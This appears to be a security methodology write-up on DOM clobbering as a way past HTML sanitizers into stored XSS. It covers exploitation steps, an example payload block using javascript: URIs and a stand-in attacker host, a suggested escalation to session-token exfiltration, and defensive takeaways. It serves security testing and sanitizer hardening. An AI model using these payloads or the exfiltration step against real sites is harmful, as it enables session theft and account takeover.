# DOM Clobbering to Bypass HTML Sanitizers via Allowlisted id/name Attributes

**Severity:** P2 — XSS bypass of sanitizer, resulting in stored XSS in user-controlled context.

## Overview

DOM clobbering exploits browser's implicit binding of named HTML elements to JS global properties. When sanitizer permits `id`/`name` on allowlisted elements without restricting values against known browser globals, attacker injects HTML that silently overwrites JS variables runtime depends on. Type confusion → code path executes attacker-controlled values as script.

## Indicators of Vulnerability

All must be true:

- Sanitizer permits `id`/`name` on one or more HTML elements
- Page JS accesses properties on `window`, `document`, or global object by name at runtime (`window.config`, `document.fetch`)
- No type check on resolved value before security-sensitive operation (navigation, URL construction, `eval`-adjacent)
- Sanitizer parse-serialize cycle doesn't strip clobbering-capable attributes

## How Bypass Works

Named HTML elements automatically exposed on `window`/`document`:

- `id="x"` → `window.x`, `document.x`
- `input`/`textarea` with `name="y"` inside `form id="z"` → `document.z.y`

Runtime accesses `window.someProperty` to retrieve URL/config; attacker injects `<a id="someProperty" href="javascript:alert(1)">` → runtime receives `HTMLAnchorElement`. Depending on subsequent `.href`, `.src`, `.url` access, attacker controls string passed to dangerous operation.

Chain:
1. Sanitizer allows `id`/`name` on permitted element
2. Attacker sets value to match global property runtime reads
3. Runtime receives HTML element reference instead of expected value
4. Type confusion → `.href`/`.value` read → dangerous context

## Exploitation

1. **Identify runtime property accesses.** Review JS loaded with sanitized content. Look for `window.*`, `document.*`, bare global names. Source maps, DevTools "Pause on caught exceptions" expose these.

2. **Audit sanitizer allowance.** Submit test HTML with `id`/`name` on each allowlisted element type. Confirm which survive.

3. **Map collision candidates.** Cross-ref accessible values vs runtime's global reads. Priority: `location`, `document`, `window`, `fetch`, `DOMParser`, `history`, `XMLHttpRequest`, `eval`, `setTimeout`, `config`, `settings`, `options`.

4. **Inject clobbering payloads.** For each candidate, inject HTML, observe via DevTools — type errors, unexpected navigations, script execution.

5. **Chain with sink.** Trace what operation uses clobbered value. Flow into `location.href`, `innerHTML`, `src`, `eval`, `javascript:` → full XSS PoC.

## Example Payloads

```html
<!-- Clobber window.x; runtime reads window.x.href -->
<a id="x" href="javascript:alert(1)"></a>

<!-- Clobber getElementById result via id collision -->
<form id="config"><input name="url" value="javascript:alert(1)"></form>

<!-- Clobber global APIs -->
<img id="DOMParser">
<a id="location" href="javascript:alert()">
<form id="fetch"><input name="url" value="//attacker.example.com"></form>
```

`<form id="fetch"><input name="url">` — `window.fetch` returns form element; `.url` returns attacker-controlled string.

## Relationship to mXSS

Frequently chained with mutation XSS:

1. Sanitizer parses + serializes HTML → "safe" output
2. Browser re-parses, DOM altered via parser quirks
3. Clobbered state influences how serializer reconstructs HTML
4. Re-parsing introduces script element / `javascript:` URI not in original output

DOM clobbering + mXSS bypasses sanitizers individually resistant to each.

## Validation

1. Inject `<a id="location" href="javascript:alert(document.domain)">`, trigger code path reading `window.location`
2. `alert(document.domain)` fires → injection context + origin confirmed
3. Escalate: replace `alert` with session token exfil to `//attacker.example.com`
4. Document: property clobbered, element type surviving sanitization, sink executing payload

## Key Takeaways

- Allowing `id`/`name` without restricting values against browser global names = sanitizer design flaw
- Attack surface = (allowlisted elements) × (allowlisted attributes) × (runtime global reads)
- Sanitizers must treat `id`/`name` values as restricted input — strip/prefix values colliding with known globals
- Strict allowlist of permitted `id` values, or prefix all user IDs with fixed namespace (`user-`)
- Runtime code should avoid reading security-sensitive values from named globals; use local variables or `Symbol`-keyed properties (can't be clobbered by HTML)
- Standard XSS test suites don't cover DOM clobbering — test sanitizers explicitly
